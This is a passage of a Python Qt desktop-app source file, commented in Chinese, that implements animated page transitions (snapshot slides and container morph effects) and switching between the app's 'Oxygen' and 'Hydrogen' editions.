        incoming_start = QPoint(0, direction * height)
        outgoing_end = QPoint(0, -direction * round(height * 0.16))
    frame_in.setGeometry(0, 0, width, height)
    frame_in.move(incoming_start)
    frame_in.show()
    frame_in.raise_()
    frame_in._manager = "place"
    if frame_out is not None:
        frame_out.setGeometry(0, 0, width, height)
        frame_out.show()

    incoming_opacity = QGraphicsOpacityEffect(frame_in)
    incoming_opacity.setOpacity(0.22)
    frame_in.setGraphicsEffect(incoming_opacity)
    outgoing_opacity = None
    if frame_out is not None:
        outgoing_opacity = QGraphicsOpacityEffect(frame_out)
        outgoing_opacity.setOpacity(1.0)
        frame_out.setGraphicsEffect(outgoing_opacity)

    group = QParallelAnimationGroup(root)
    incoming_motion = QPropertyAnimation(frame_in, b"pos", group)
    incoming_motion.setDuration(490)
    incoming_motion.setStartValue(incoming_start)
    incoming_motion.setEndValue(QPoint(0, 0))
    spring = QEasingCurve(QEasingCurve.Type.OutBack)
    spring.setOvershoot(0.64)
    incoming_motion.setEasingCurve(spring)
    group.addAnimation(incoming_motion)

    incoming_fade = QPropertyAnimation(incoming_opacity, b"opacity", group)
    incoming_fade.setDuration(330)
    incoming_fade.setStartValue(0.22)
    incoming_fade.setEndValue(1.0)
    incoming_fade.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(incoming_fade)

    if frame_out is not None:
        outgoing_motion = QPropertyAnimation(frame_out, b"pos", group)
        outgoing_motion.setDuration(390)
        outgoing_motion.setStartValue(QPoint(0, 0))
        outgoing_motion.setEndValue(outgoing_end)
        outgoing_motion.setEasingCurve(QEasingCurve.Type.OutCubic)
        group.addAnimation(outgoing_motion)
        outgoing_fade = QPropertyAnimation(outgoing_opacity, b"opacity", group)
        outgoing_fade.setDuration(300)
        outgoing_fade.setStartValue(1.0)
        outgoing_fade.setEndValue(0.0)
        outgoing_fade.setEasingCurve(QEasingCurve.Type.OutCubic)
        group.addAnimation(outgoing_fade)

    is_animating = True
    animation_state = {
        "frame_out": frame_out,
        "frame_in": frame_in,
        "source_widget": source_widget,
        "group": group,
    }
    _qt_page_animation = group

    def finish():
        global is_animating, animation_state, _qt_page_animation, current_frame
        global pending_frame, pending_source_widget
        if frame_out is not None and _widget_exists(frame_out):
            frame_out.hide()
            frame_out.move(0, 0)
            frame_out._manager = ""
            frame_out.setGraphicsEffect(None)
        if _widget_exists(frame_in):
            frame_in.setGraphicsEffect(None)
            frame_in.setGeometry(0, 0, width, height)
            frame_in.show()
            frame_in.raise_()
            frame_in._manager = "place"
        current_frame = frame_in
        is_animating = False
        animation_state = None
        _qt_page_animation = None
        update_navigation_state(frame_in)
        _refresh_page_after_motion(frame_in)
        queued, queued_source = pending_frame, pending_source_widget
        pending_frame = None
        pending_source_widget = None
        if queued is not None and queued is not frame_in:
            root.after_idle(lambda: navigate_to(queued, queued_source))

    group.finished.connect(finish)
    group.start()


# 桌面审阅：页面快照覆盖层独立于真实业务控件，绘制时保留像素比例；结束时应销毁覆盖层并恢复真实页面。
class _SnapshotLayer(QWidget):
    """只绘制页面控件透明通道的轻量合成层，磨砂底板始终由父控件绘制。"""
    def __init__(self, parent, pixmap):
        super().__init__(parent)
        self._pixmap = pixmap
        self._opacity = 1.0
        self._scale = 1.0
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        # 快照只保存页面控件本身的 ARGB；动画阶段与静止阶段都让
        # glass_card 作为唯一磨砂底板，避免不透明/半透明材质交接闪烁。
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        self.setAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent, False)

    def getOpacity(self):
        return self._opacity

    def setOpacity(self, value):
        self._opacity = max(0.0, min(1.0, float(value)))
        self.update()

    opacity = Property(float, getOpacity, setOpacity)

    def getScale(self):
        return self._scale

    def setScale(self, value):
        self._scale = max(0.94, min(1.03, float(value)))
        self.update()

    scale = Property(float, getScale, setScale)

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.SmoothPixmapTransform, True)
        painter.setOpacity(self._opacity)
        painter.translate(self.width() / 2, self.height() / 2)
        painter.scale(self._scale, self._scale)
        painter.translate(-self.width() / 2, -self.height() / 2)
        # QPixmap 已带设备像素比，按原点绘制可保持物理像素 1:1，
        # 避免 drawPixmap(targetRect, ...) 在高 DPI 下再次插值字体。
        painter.drawPixmap(QPoint(0, 0), self._pixmap)

# 桌面审阅：在透明画布抓取页面，父层玻璃背景不参与移动；快照只承载过渡画面，不接管输入或网络状态。
def _page_snapshot(widget, width, height):
    """按当前屏幕物理像素捕获透明页面，避免高 DPI 动画文字被放大。"""
    widget.setGeometry(0, 0, width, height)
    widget.ensurePolished()
    pixel_ratio = max(1.0, float(widget.devicePixelRatioF()))
    snapshot = QPixmap(
        max(1, round(width * pixel_ratio)),
        max(1, round(height * pixel_ratio)))
    snapshot.setDevicePixelRatio(pixel_ratio)
    snapshot.fill(Qt.GlobalColor.transparent)
    painter = QPainter(snapshot)
    widget.render(painter, QPoint(0, 0))
    painter.end()
    return snapshot


def _widget_snapshot(widget):
    """捕获共享来源控件，保留显示器 DPI 与圆角透明区域。"""
    widget.ensurePolished()
    width = max(1, widget.width())
    height = max(1, widget.height())
    pixel_ratio = max(1.0, float(widget.devicePixelRatioF()))
    snapshot = QPixmap(
        max(1, round(width * pixel_ratio)),
        max(1, round(height * pixel_ratio)))
    snapshot.setDevicePixelRatio(pixel_ratio)
    snapshot.fill(Qt.GlobalColor.transparent)
    painter = QPainter(snapshot)
    widget.render(painter, QPoint(0, 0))
    painter.end()
    return snapshot


# 桌面审阅：历史形变绘制辅助层用于合成视觉；实际最终容器转场采用下面的实时页面效果与 _LiveMorphSurface。
class _MorphLayer(QWidget):
    """共享容器形变层：扩大裁剪窗口，并分层揭示二级页面内容。"""
    def __init__(self, parent, base_pixmap, detail_pixmap, source_pixmap,
                 source_rect, source_radius=14.0, source_color=None):
        super().__init__(parent)
        self._base_pixmap = base_pixmap
        self._detail_pixmap = detail_pixmap
        self._source_pixmap = source_pixmap
        self._source_rect = QRectF(*source_rect)
        self._source_radius = float(source_radius)
        self._source_color = _qt_color(source_color or COLOR_CARD_GLASS)
        self._progress = 0.0
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)

    def getProgress(self):
        return self._progress

    def setProgress(self, value):
        self._progress = max(0.0, min(1.0, float(value)))
        self.update()

    progress = Property(float, getProgress, setProgress)

    @staticmethod
    def _reveal(value, start, end):
        if end <= start:
            return 1.0
        amount = max(0.0, min(1.0, (value - start) / (end - start)))
        return amount * amount * (3.0 - 2.0 * amount)

    def _morph_rect(self, progress):
        target = QRectF(self.rect())
        source = self._source_rect
        return QRectF(
            source.x() + (target.x() - source.x()) * progress,
            source.y() + (target.y() - source.y()) * progress,
            source.width() + (target.width() - source.width()) * progress,
            source.height() + (target.height() - source.height()) * progress,
        )

    def _draw_detail_band(self, painter, morph_path, top, bottom, opacity, offset):
        if opacity <= 0.001 or bottom <= top:
            return
        painter.save()
        painter.setClipPath(morph_path)
        painter.setClipRect(QRectF(0, top, self.width(), bottom - top),
                            Qt.ClipOperation.IntersectClip)
        painter.setOpacity(opacity)
        painter.translate(0, offset)
        painter.drawPixmap(QPoint(0, 0), self._detail_pixmap)
        painter.restore()

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.setRenderHint(QPainter.RenderHint.SmoothPixmapTransform, True)
        progress = self._progress

        # 两端直接绘制对应页面，确保动画开始和落位画面逐像素一致。
        if progress <= 0.0001:
            painter.drawPixmap(QPoint(0, 0), self._base_pixmap)
            return
        if progress >= 0.9999:
            painter.drawPixmap(QPoint(0, 0), self._detail_pixmap)
            return

        morph_rect = self._morph_rect(progress)
        radius = self._source_radius + (28.0 - self._source_radius) * progress
        morph_path = QPainterPath()
        morph_path.addRoundedRect(morph_rect, radius, radius)

        # 旧页面整体柔和淡出，只在来源控件的固定矩形内挖空并由来源
        # 快照接管。扩张边界不再硬切旧页面文字，避免半截标题和细线。
        outside_path = QPainterPath()
        outside_path.setFillRule(Qt.FillRule.OddEvenFill)
        outside_path.addRect(QRectF(self.rect()))
        outside_path.addRect(self._source_rect)
        base_opacity = 1.0 - self._reveal(progress, 0.20, 0.92)
        if base_opacity > 0.001:
            painter.save()
            painter.setClipPath(outside_path)
            painter.setOpacity(base_opacity)
            painter.drawPixmap(QPoint(0, 0), self._base_pixmap)
            painter.restore()

        # 容器扩张阶段的轻质漫反射与弱边缘，只用于说明形变边界；
        # 接近完整页面时归零，不改变最终磨砂透明度。
        material_mix = self._reveal(progress, 0.05, 0.40)
        target_surface = _qt_color(COLOR_CARD_GLASS)
        surface = QColor(
            round(self._source_color.red() +
                  (target_surface.red() - self._source_color.red()) * material_mix),
            round(self._source_color.green() +
                  (target_surface.green() - self._source_color.green()) * material_mix),
            round(self._source_color.blue() +
                  (target_surface.blue() - self._source_color.blue()) * material_mix),
        )
        material_alpha = 116.0 + (40.0 - 116.0) * material_mix
        surface.setAlpha(round(material_alpha * (1.0 - progress)))
        painter.fillPath(morph_path, surface)
        edge = _qt_color(COLOR_BORDER)
        edge.setAlpha(round(72 * (1.0 - progress)))
        painter.setPen(QPen(edge, 1.0))
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(morph_path)

        # 只让来源内容保持原尺寸淡出；被扩大的是容器材质，而不是文字、
        # 图标或按钮高光，避免“+”号被拉伸成残缺图形和颜色细线。
        source_opacity = 1.0 - self._reveal(progress, 0.04, 0.30)
        if source_opacity > 0.001:
            painter.save()
            painter.setClipPath(morph_path)
            painter.setOpacity(source_opacity)
            painter.drawPixmap(
                QPoint(round(self._source_rect.x()), round(self._source_rect.y())),
                self._source_pixmap)
            painter.restore()

        header_bottom = min(128.0, float(self.height()))
        footer_top = max(header_bottom, float(self.height()) - 108.0)
        # 等容器实际覆盖相应区域后再揭示控件，防止最终位置上的输入框、
        # 按钮边缘先以几条颜色线的形式露出来。
        header_opacity = self._reveal(progress, 0.92, 0.990)
        body_opacity = self._reveal(progress, 0.93, 0.995)
        footer_opacity = self._reveal(progress, 0.95, 0.998)
        self._draw_detail_band(
            painter, morph_path, 0.0, header_bottom,
            header_opacity, 8.0 * (1.0 - header_opacity))
        self._draw_detail_band(
            painter, morph_path, header_bottom, footer_top,
            body_opacity, 12.0 * (1.0 - body_opacity))
        self._draw_detail_band(
            painter, morph_path, footer_top, float(self.height()),
            footer_opacity, 8.0 * (1.0 - footer_opacity))


def _rounded_region(rect, radius):
    """用 QRegion 组合出稳定的圆角裁剪区，避免逐帧创建位图遮罩。"""
    x, y, width, height = (round(rect.x()), round(rect.y()),
                           max(1, round(rect.width())), max(1, round(rect.height())))
    radius = max(0, min(round(radius), width // 2, height // 2))
    if radius <= 1:
        return QRegion(QRect(x, y, width, height))
    diameter = radius * 2
    region = QRegion(QRect(x + radius, y, max(1, width - diameter), height))
    region |= QRegion(QRect(x, y + radius, width, max(1, height - diameter)))
    ellipse = QRegion.RegionType.Ellipse
    region |= QRegion(QRect(x, y, diameter, diameter), ellipse)
    region |= QRegion(QRect(x + width - diameter, y, diameter, diameter), ellipse)
    region |= QRegion(QRect(x, y + height - diameter, diameter, diameter), ellipse)
    region |= QRegion(QRect(x + width - diameter, y + height - diameter,
                            diameter, diameter), ellipse)
    return region


# 桌面审阅：图形效果负责裁剪与渐显真实详情内容，完成后要移除效果，避免后续正常绘制继续受过渡参数限制。
class _MorphContentEffect(QGraphicsEffect):
    """让真实 QWidget 内容围绕点击源轻微缩放，杜绝整页侧向滑入。"""
    def __init__(self, source_rect, parent=None):
        super().__init__(parent)
        source = (QRectF(*source_rect)
                  if isinstance(source_rect, (tuple, list)) else QRectF(source_rect))
        center = source.center()
        self._anchor_x = float(center.x())
        self._anchor_y = float(center.y())
        self._morph_progress = 0.0
        self._opacity = 0.0

    def setMorphProgress(self, value):
        self._morph_progress = max(0.0, min(1.0, float(value)))
        self.update()

    def getOpacity(self):
        return self._opacity

    def setOpacity(self, value):
        self._opacity = max(0.0, min(1.0, float(value)))
        self.update()

    opacity = Property(float, getOpacity, setOpacity)

    def draw(self, painter):
        if self._opacity <= 0.001:
            return
        progress = self._morph_progress
        smooth = progress * progress * (3.0 - 2.0 * progress)
        # 内容只做克制的中心缩放；大幅形变由磨砂容器承担，避免文字
        # 在动画末段产生明显的重采样清晰度跳变。
        scale = 0.92 + 0.08 * smooth
        painter.save()
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.setRenderHint(QPainter.RenderHint.TextAntialiasing, True)
        painter.setRenderHint(QPainter.RenderHint.SmoothPixmapTransform, True)
        painter.setOpacity(self._opacity)
        painter.translate(self._anchor_x, self._anchor_y)
        painter.scale(scale, scale)
        painter.translate(-self._anchor_x, -self._anchor_y)
        self.drawSource(painter)
        painter.restore()


# 桌面审阅：实时形变表面仅绘制容器外形并驱动详情页裁剪进度；不复制或持久化详情业务数据。
class _LiveMorphSurface(QWidget):
    """真实 UI 的动态容器：只绘制材质，并直接裁剪目标 QWidget。"""
    def __init__(self, parent, target_page, source_rect, source_radius, source_color,
                 content_effect=None):
        super().__init__(parent)
        self._target_page = target_page
        self._content_effect = content_effect
        self._source_rect = QRectF(*source_rect)
        self._source_radius = float(source_radius)
        self._source_color = _qt_color(source_color)
        self._progress = 0.0
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)

    def getProgress(self):
        return self._progress

    def _current_rect(self):
        target = QRectF(self.rect())
        source = self._source_rect
        progress = self._progress
        return QRectF(
            source.x() + (target.x() - source.x()) * progress,
            source.y() + (target.y() - source.y()) * progress,
            source.width() + (target.width() - source.width()) * progress,
            source.height() + (target.height() - source.height()) * progress,
        )

    def setProgress(self, value):
        self._progress = max(0.0, min(1.0, float(value)))
        current = self._current_rect()
        radius = self._source_radius + (28.0 - self._source_radius) * self._progress
        if _widget_exists(self._target_page):
            self._target_page.setMask(_rounded_region(current, radius))
        if self._content_effect is not None:
            self._content_effect.setMorphProgress(self._progress)
        self.update()

    progress = Property(float, getProgress, setProgress)

    def paintEvent(self, _event):
        if self._progress <= 0.001 or self._progress >= 0.999:
            return
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        rect = self._current_rect()
        radius = self._source_radius + (28.0 - self._source_radius) * self._progress
        path = QPainterPath()
        path.addRoundedRect(rect, radius, radius)
        mix = min(1.0, self._progress / 0.42)
        target_color = _qt_color(COLOR_CARD_GLASS)
        material = QColor(
            round(self._source_color.red() + (target_color.red() - self._source_color.red()) * mix),
            round(self._source_color.green() + (target_color.green() - self._source_color.green()) * mix),
            round(self._source_color.blue() + (target_color.blue() - self._source_color.blue()) * mix),
        )
        appear = max(0.0, min(1.0, self._progress / 0.08))
        appear = appear * appear * (3.0 - 2.0 * appear)
        settle = max(0.0, min(1.0, (self._progress - 0.78) / 0.22))
        settle = settle * settle * (3.0 - 2.0 * settle)
        # 形变外壳在大部分动画阶段保持可见，明确表现为从点击区域
        # 向四周生长；接近完整页面时才融入原有磨砂底板。
        material.setAlpha(round(88.0 * appear * (1.0 - settle)))
        painter.fillPath(path, material)
        edge = _qt_color(COLOR_BORDER)
        edge.setAlpha(round(76.0 * appear * (1.0 - settle)))
        painter.setPen(QPen(edge, 1.0))
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(path)


def _page_transition_opacity(page, opacity):
    """为真实页面安装临时合成透明度，返回可供 QPropertyAnimation 使用。"""
    effect = getattr(page, "_morph_opacity_effect", None)
    if effect is None:
        effect = QGraphicsOpacityEffect(page)
        page.setGraphicsEffect(effect)
        page._morph_opacity_effect = effect
    effect.setOpacity(float(opacity))
    return effect


def _page_transition_morph(page, source_rect, opacity, progress):
    """安装同一来源中心的真实内容缩放与透明度合成。"""
    _clear_page_transition_effect(page)
    effect = _MorphContentEffect(source_rect, page)
    effect.setOpacity(opacity)
    effect.setMorphProgress(progress)
    page.setGraphicsEffect(effect)
    page._morph_opacity_effect = effect
    return effect


def _clear_page_transition_effect(page):
    effect = getattr(page, "_morph_opacity_effect", None)
    if effect is not None:
        try:
            page.setGraphicsEffect(None)
        except RuntimeError:
            pass
        page._morph_opacity_effect = None


# 桌面审阅：最终详情转场：以来源控件矩形展开/收回真实子页，好友资料额外冻结聊天背景并保存滚动值。
def _start_container_transition(frame_out, frame_in, source_widget, returning=False):
    """裁剪并显示真实二级页面；好友资料转场冻结聊天背景以稳定布局。"""
    global is_animating, animation_state, _qt_page_animation, current_frame
    if (not _widget_exists(frame_out) or not _widget_exists(frame_in)
            or not _widget_exists(source_widget)):
        return False

    root.update_idletasks()
    width = max(glass_card.width(), 1)
    height = max(glass_card.height(), 1)
    base_page = frame_in if returning else frame_out
    detail_page = frame_out if returning else frame_in
    profile_transition = detail_page is globals().get("profile_frame")
    preserved_chat_scroll = None
    chat_scroll_widget = globals().get("chat_scroll")
    if profile_transition and _widget_exists(chat_scroll_widget):
        preserved_chat_scroll = chat_scroll_widget.verticalScrollBar().value()
    source_rect = _widget_rect_in_glass(source_widget, width, height)
    source_options = getattr(source_widget, "_options", {})
    source_radius = float(source_options.get("corner_radius", 14))
    source_color = source_options.get("fg_color", COLOR_CARD_GLASS)

    for page in (base_page, detail_page):
        page.setGeometry(0, 0, width, height)
        page.show()
        page._manager = "place"
    root.update_idletasks()

    # 好友资料的来源页包含实时聊天滚动区。转场期间使用一次性透明快照
    # 固定其视觉位置，后台消息布局或延迟刷新不再让背景内容上下跳动。
    base_snapshot_layer = None
    base_visual = base_page
    if profile_transition:
        base_snapshot_layer = _SnapshotLayer(
            glass_card, _page_snapshot(base_page, width, height))
        base_snapshot_layer.setGeometry(0, 0, width, height)
        base_snapshot_layer.show()
        base_page.hide()
        base_page._manager = ""
        base_visual = base_snapshot_layer
    base_visual.raise_()
    base_effect = _page_transition_opacity(base_visual, 0.0 if returning else 1.0)
    detail_effect = _page_transition_morph(
        detail_page, source_rect, 1.0 if returning else 0.0,
        1.0 if returning else 0.0)
    surface = _LiveMorphSurface(
        glass_card, detail_page, source_rect, source_radius, source_color,
        content_effect=detail_effect)
    surface.setGeometry(0, 0, width, height)
    surface.setProgress(1.0 if returning else 0.0)
    surface.show()
    surface.raise_()
    detail_page.raise_()

    duration = 470 if returning else 540
    group = QParallelAnimationGroup(root)
    morph = QPropertyAnimation(surface, b"progress", group)
    morph.setDuration(duration)
    morph.setStartValue(1.0 if returning else 0.0)
    morph.setEndValue(0.0 if returning else 1.0)
    morph.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(morph)

    base_fade = QPropertyAnimation(base_effect, b"opacity", group)
    base_fade.setDuration(duration)
    base_fade.setStartValue(0.0 if returning else 1.0)
    if returning:
        base_fade.setKeyValueAt(0.16, 0.0)
        base_fade.setKeyValueAt(0.76, 1.0)
        base_fade.setEndValue(1.0)
    else:
        base_fade.setKeyValueAt(0.16, 1.0)
        base_fade.setKeyValueAt(0.76, 0.0)
        base_fade.setEndValue(0.0)
    base_fade.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(base_fade)

    detail_fade = QPropertyAnimation(detail_effect, b"opacity", group)
    detail_fade.setDuration(duration)
    detail_fade.setStartValue(1.0 if returning else 0.0)
    if returning:
        detail_fade.setKeyValueAt(0.34, 0.0)
        detail_fade.setEndValue(0.0)
    else:
        detail_fade.setKeyValueAt(0.54, 0.0)
        detail_fade.setKeyValueAt(0.88, 1.0)
        detail_fade.setEndValue(1.0)
    detail_fade.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(detail_fade)

    is_animating = True
    animation_state = {
        "frame_out": frame_out,
        "frame_in": frame_in,
        "source_widget": source_widget,
        "transition_kind": "container_return" if returning else "container_forward",
        "group": group,
        "overlays": ((surface, base_snapshot_layer)
                     if base_snapshot_layer is not None else (surface,)),
        "live_pages": (base_page, detail_page),
    }
    _qt_page_animation = group

    # 桌面审阅：正常完成时恢复页可见性、释放临时表面/快照/动画组，再消费最后一次待切页，避免中途重入叠加动画。
    def finish():
        global is_animating, animation_state, _qt_page_animation, current_frame
        global pending_frame, pending_source_widget
        detail_page.clearMask()
        surface.hide()
        surface.deleteLater()
        if base_snapshot_layer is not None:
            _clear_page_transition_effect(base_snapshot_layer)
            base_snapshot_layer.hide()
            base_snapshot_layer.deleteLater()
        if _widget_exists(frame_out):
            frame_out.hide()
            frame_out.move(0, 0)
            frame_out._manager = ""
        if _widget_exists(frame_in):
            frame_in.setGeometry(glass_card.rect())
            frame_in.show()
            frame_in.raise_()
            frame_in._manager = "place"
        if base_snapshot_layer is None:
            _clear_page_transition_effect(base_page)
        _clear_page_transition_effect(detail_page)
        if returning:
            page_transition_sources.pop(frame_out, None)
        current_frame = frame_in
        is_animating = False
        animation_state = None
        _qt_page_animation = None
        update_navigation_state(frame_in)
        if (profile_transition and frame_in is globals().get("social_frame")
                and _widget_exists(chat_scroll_widget)):
            # 详情页返回时聊天内容并未改变，不再做四轮高度重算；恢复进入
            # 前的滚动值即可，避免最终一帧再次上下跳动。
            if preserved_chat_scroll is not None:
                chat_scroll_widget.verticalScrollBar().setValue(preserved_chat_scroll)
            chat_scroll_widget.viewport().update()
        else:
            _refresh_page_after_motion(frame_in)
        queued, queued_source = pending_frame, pending_source_widget
        pending_frame = None
        pending_source_widget = None
        if queued is not None and queued is not frame_in:
            root.after_idle(lambda: navigate_to(queued, queued_source))
        group.deleteLater()

    group.finished.connect(finish)
    group.start()
    return True


# 桌面审阅：第三次且最终生效的 slide_transition：详情交给实时容器形变，其余页面移动两张高 DPI 透明快照。
# 桌面审阅：缺少有效详情来源时直接安全落位；正常结束才恢复真实页面并处理排队导航。
def slide_transition(frame_out, frame_in, direction=None, transition_kind="vertical", source_widget=None):
    """移动高 DPI 透明快照；磨砂底板固定，文字物理像素保持 1:1。"""
    # 文件上方还保留同名实现。正常启动完成后，导航使用这里最后绑定的版本。
    # 侧栏换页与二级卡片形变共用入口，后者要保留触发控件的几何信息才能按原路返回。
    global is_animating, animation_state, _qt_page_animation, current_frame
    if frame_out is frame_in or not _widget_exists(frame_in):
        _force_page_visible(frame_in)
        return
    if transition_kind in ("container_forward", "container_return"):
        if _start_container_transition(
                frame_out, frame_in, source_widget,
                returning=transition_kind == "container_return"):
            return
        # 二级容器形变缺少有效来源时直接安全落位，绝不退回到整页侧滑，
        # 避免同一次点击先出现按钮扩张、随后又叠加一层滑入动画。
        _force_page_visible(frame_in)
        return
    root.update_idletasks()
    width = max(glass_card.width(), 1)
    height = max(glass_card.height(), 1)
    if direction is None:
        old_position = page_positions.get(frame_out, 0.0)
        new_position = page_positions.get(frame_in, old_position + 1.0)
        direction = 1 if new_position >= old_position else -1

    incoming_start = QPoint(0, direction * height)
    outgoing_end = QPoint(0, -direction * height)

    frame_in.setGeometry(0, 0, width, height)
    frame_in.ensurePolished()
    incoming_pixmap = _page_snapshot(frame_in, width, height)
    outgoing_pixmap = (_page_snapshot(frame_out, width, height)
                       if frame_out is not None and _widget_exists(frame_out)
                       else QPixmap(max(1, width), max(1, height)))

    outgoing_layer = _SnapshotLayer(glass_card, outgoing_pixmap)
    incoming_layer = _SnapshotLayer(glass_card, incoming_pixmap)
    outgoing_layer.setGeometry(0, 0, width, height)
    incoming_layer.setGeometry(0, 0, width, height)
    incoming_layer.move(incoming_start)
    outgoing_layer.show()
    incoming_layer.show()
    outgoing_layer.raise_()
    incoming_layer.raise_()
    outgoing_layer.repaint()
    if frame_out is not None and _widget_exists(frame_out):
        frame_out.hide()
        frame_out._manager = ""
    frame_in.hide()
    frame_in._manager = ""

    group = QParallelAnimationGroup(root)
    incoming_motion = QPropertyAnimation(incoming_layer, b"pos", group)
    incoming_motion.setDuration(420)
    incoming_motion.setStartValue(incoming_start)
    incoming_motion.setKeyValueAt(0.78, QPoint(0, -direction * 3))
    incoming_motion.setKeyValueAt(0.92, QPoint(0, direction))
    incoming_motion.setEndValue(QPoint(0, 0))
    incoming_motion.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(incoming_motion)

    outgoing_motion = QPropertyAnimation(outgoing_layer, b"pos", group)
    outgoing_motion.setDuration(420)
    outgoing_motion.setStartValue(QPoint(0, 0))
    outgoing_motion.setKeyValueAt(
        0.78, QPoint(0, -direction * (height + 3)))
    outgoing_motion.setKeyValueAt(
        0.92, QPoint(0, -direction * (height - 1)))
    outgoing_motion.setEndValue(outgoing_end)
    outgoing_motion.setEasingCurve(QEasingCurve.Type.OutCubic)
    group.addAnimation(outgoing_motion)

    is_animating = True
    animation_state = {
        "frame_out": frame_out,
        "frame_in": frame_in,
        "source_widget": source_widget,
        "group": group,
        "overlays": (outgoing_layer, incoming_layer),
    }
    _qt_page_animation = group

    def finish():
        global is_animating, animation_state, _qt_page_animation, current_frame
        global pending_frame, pending_source_widget
        for layer in (outgoing_layer, incoming_layer):
            layer.hide()
            layer.deleteLater()
        if frame_out is not None and _widget_exists(frame_out):
            frame_out.hide()
            frame_out.move(0, 0)
            frame_out._manager = ""
        frame_in.setGeometry(glass_card.rect())
        frame_in.show()
        frame_in.raise_()
        frame_in._manager = "place"
        current_frame = frame_in
        is_animating = False
        animation_state = None
        _qt_page_animation = None
        update_navigation_state(frame_in)
        _refresh_page_after_motion(frame_in)
        queued, queued_source = pending_frame, pending_source_widget
        pending_frame = None
        pending_source_widget = None
        if queued is not None and queued is not frame_in:
            root.after_idle(lambda: navigate_to(queued, queued_source))
        group.deleteLater()

    group.finished.connect(finish)
    group.start()


def desktop_oxygen_active():
    return DESKTOP_EDITION == "oxygen" and desktop_feature_enabled("oxygen")


def _desktop_page_allowed(page):
    if page is globals().get("ai_frame"):
        return desktop_feature_enabled("ai_search") and (
            desktop_ai_origin == "search" or
            (desktop_ai_origin == "assistant" and desktop_oxygen_active() and desktop_feature_enabled("oxygen_assistant")))
    if page in (globals().get("desktop_feed_frame"), globals().get("desktop_life_frame")):
        return desktop_oxygen_active()
    return True


def _prepare_desktop_oxygen_page(page):
    """Create each Oxygen surface only when its account, edition and feature are active."""
    global desktop_feed_view, desktop_life_view
    if page is None or not desktop_oxygen_active():
        return
    if page is globals().get("desktop_feed_frame") and desktop_feature_enabled("oxygen_feed"):
        if desktop_feed_view is not None:
            desktop_feed_view.show()
            return
        from jimi_desktop_oxygen import DesktopOxygenFeed
        view = desktop_feed_view = DesktopOxygenFeed(
            page, CURRENT_PHONE, desktop_request_for(CURRENT_PHONE, DESKTOP_SESSION),
            base_url=DESKTOP_API_URL, token=DESKTOP_LOGIN.get("oxygen_token", ""),
            open_anime=open_desktop_anime, share=share_desktop_oxygen, enabled=desktop_feature_enabled,
            data_root=USER_DATA_DIR,
            on_interest=desktop_personalization.feed if desktop_personalization is not None else None)
    elif page is globals().get("desktop_life_frame") and desktop_feature_enabled("oxygen_life"):
        if desktop_life_view is not None:
            desktop_life_view.show()
            return
        from jimi_desktop_oxygen import DesktopOxygenLife
        view = desktop_life_view = DesktopOxygenLife(page, USER_DATA_DIR, account=CURRENT_PHONE,
                                                    enabled=desktop_feature_enabled)
    else:
        return
    layout = QVBoxLayout(page)
    layout.setContentsMargins(14, 8, 14, 8)
    layout.addWidget(view)
    view.set_theme(dark=APPEARANCE_MODE == "dark", accent=COLOR_BLUE_BTN)


def focus_desktop_search():
    page, session = home_frame, DESKTOP_SESSION
    navigate_to(page)

    def focus_field():
        if DESKTOP_SESSION is session and current_frame is page:
            home_search_box.setFocus(Qt.FocusReason.ShortcutFocusReason)
            home_search_box.selectAll()

    run_after_animation(focus_field)


def update_desktop_edition():
    global pending_frame, pending_source_widget, desktop_ai_origin, desktop_ai_pending
    global desktop_ai_context_files, current_ai_history_record, ai_chat_context
    if not _widget_exists(globals().get("desktop_home_button")):
        return
    active = desktop_oxygen_active()
    desktop_home_button.setVisible(active)
    desktop_life_button.setVisible(active)
    assistant_button = globals().get("desktop_assistant_button")
    if _widget_exists(assistant_button):
        show_assistant = active and desktop_feature_enabled("oxygen_assistant") and desktop_feature_enabled("ai_search")
        if show_assistant and assistant_button._manager != "pack":
            assistant_button.pack(side="left", padx=10)
        elif not show_assistant:
            assistant_button.pack_forget()
    if _widget_exists(globals().get("edition_switch_title")):
        edition_switch_title.configure(text=f"切换至 JIMI {'Hydrogen' if active else 'Oxygen'}")
    if _widget_exists(globals().get("edition_switch_card")):
        edition_switch_card.setVisible(desktop_feature_enabled("edition_switch"))
    if pending_frame is not None and not _desktop_page_allowed(pending_frame):
        pending_frame = pending_source_widget = None
    transition = animation_state or {}
    if any(page is not None and not _desktop_page_allowed(page)
           for page in (current_frame, transition.get("frame_in"), transition.get("frame_out"))):
        _force_page_visible(home_frame)
    if desktop_ai_origin == "assistant" and not _desktop_page_allowed(ai_frame):
        # A reply dispatched before the edition changed must not reopen the old conversation.
        desktop_ai_pending = desktop_ai_origin = current_ai_history_record = None
        desktop_ai_context_files, ai_chat_context = [], []
        stop_qt_progress_animation(ai_loading_bar)
        ai_loading_bar.pack_forget()
        ai_send_btn.configure(text="发送", state="normal")
        ai_followup_box.configure(state="normal")
        ai_followup_box.clear()
        ai_textbox.clear()
        ai_attachment_button.configure(text="附件 · Plus")
        ai_page_title.configure(text="基米思考")
    update_navigation_state(current_frame)


def switch_desktop_edition():
    # edition 选择功能集合，style 选择外观，两者是独立维度。新增 Oxygen 专属页时，
    # 除了侧栏可见性，还需同步 _desktop_page_allowed 和 update_desktop_edition，
    # 确保切回 Hydrogen 后旧导航或快捷键不能重新显示该页。
